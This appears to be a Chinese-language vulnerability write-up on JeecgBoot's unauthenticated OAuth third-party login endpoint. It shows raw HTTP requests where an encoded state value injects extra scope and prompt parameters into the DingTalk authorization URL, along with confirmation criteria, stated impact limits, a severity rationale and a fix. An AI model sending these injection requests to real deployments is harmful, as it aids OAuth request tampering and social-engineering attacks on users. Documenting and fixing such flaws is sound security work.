# JeecgBoot 第三方登录 state 未编码 → OAuth 授权请求参数注入

## 0. 定位与前缀
真实 API 前缀从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取（常见 `/jeecgboot`；猜 `/jeecg-boot` 会命中 SPA 兜底页）。
`/sys/thirdLogin/**` 整段在 Shiro anon 名单内，零凭据可达。

## 1. 基线：确认 provider 真实配置 + state 原样落位
```
GET /jeecgboot/sys/thirdLogin/oauth2/dingtalk/login?tenantId=0&state=art148331 HTTP/1.1
Host: <HOST>
Accept: */*
```
```
HTTP/1.1 302
Location: https://login.dingtalk.com/oauth2/auth?redirect_uri=https%3A%2F%2F<HOST>%2Fjeecg-boot%2Fsys%2FthirdLogin%2Foauth2%2Fdingtalk%2Fcallback%3FtenantId%3D0&response_type=code&client_id=1&scope=openid&state=art148331&prompt=consent
```
判据：302 + Location 指向 IdP，且 `state=` 后就是传入值 ⇒ provider 已配置、可注入。
反例：`200 / 99B {"code":500,"message":"租户不存在！"}` = 该 tenantId 未配置此应用（换 tenantId 或换 source）。

## 2. 决定性一击：state 解码后未二次编码，%26/%3D 成为授权 URL 的分隔符
```
GET /jeecgboot/sys/thirdLogin/oauth2/dingtalk/login?tenantId=0&state=art%26scope%3Dopenid%26prompt%3Dnone HTTP/1.1
Host: <HOST>
Accept: */*
```
```
HTTP/1.1 302
Location: https://login.dingtalk.com/oauth2/auth?redirect_uri=...&response_type=code&client_id=1&scope=openid&state=art&scope=openid&prompt=none&prompt=consent
```
客户端只发了一个 state 参数，服务端解成 `art&scope=openid&prompt=none` 后**直接字符串拼接**，于是授权 URL 里出现两个 `scope`、两个 `prompt`——按 URL 解析规则是覆盖/并列，属真实的授权请求参数注入，而非单纯回显。

## 3. 判据三件套（缺一不可）
1. 302 且 Location 中 `&` 未被二次编码（能看到 `&state=art&scope=openid`）；
2. 同一参数名出现两次（本例 scope / prompt）；
3. 对照：若服务端正确二次编码，应看到 `state=art%26scope%3Dopenid%26prompt%3Dnone` 且 scope/prompt 各只一次 ⇒ 该形态即证伪。

## 4. 影响与边界（如实，不放大）
已证：① 该叶零凭据可达且真实外跳（302 + 完整授权 URL）；② state 未做 URL 编码，注入的分隔符成为授权 URL 独立参数；③ 注入点位于可信域名上的链接（社工投递面），tenantId 可指定。
未证：未验证 IdP 对重复参数（尤其第二个 `redirect_uri` / `response_type` / `client_id`）的取值策略，故**不声称授权码改道或会话接管**。
操作红线：验证只用无害参数名（scope/prompt），不要向真实用户投递，不要投 redirect_uri。
定 medium 而非 high 即因端到端影响未落地。

## 5. 相邻事实（省时间）
- `dingding` 与 `dingtalk` 是两个不同 source，非别名：`/oauth2/dingding/login?tenantId=0` → `200 / 99B {"code":500,"message":"租户不存在！"}`。
- `tenantId` 由 `Integer.parseInt` 消费：`tenantId=0%27` → `{"message":"操作失败，For input string: \"0'\""}`，超大整数同理 ⇒ 该参数**不存在 SQL 注入**，别在这条线上做差分。

## 6. 修复方向
state 生成侧应使用不可预测随机值并与会话绑定；服务端拼接前对 state 做完整 URL 编码（encodeURIComponent 等价），或使用 URI 构造器逐参数拼装而非字符串拼接。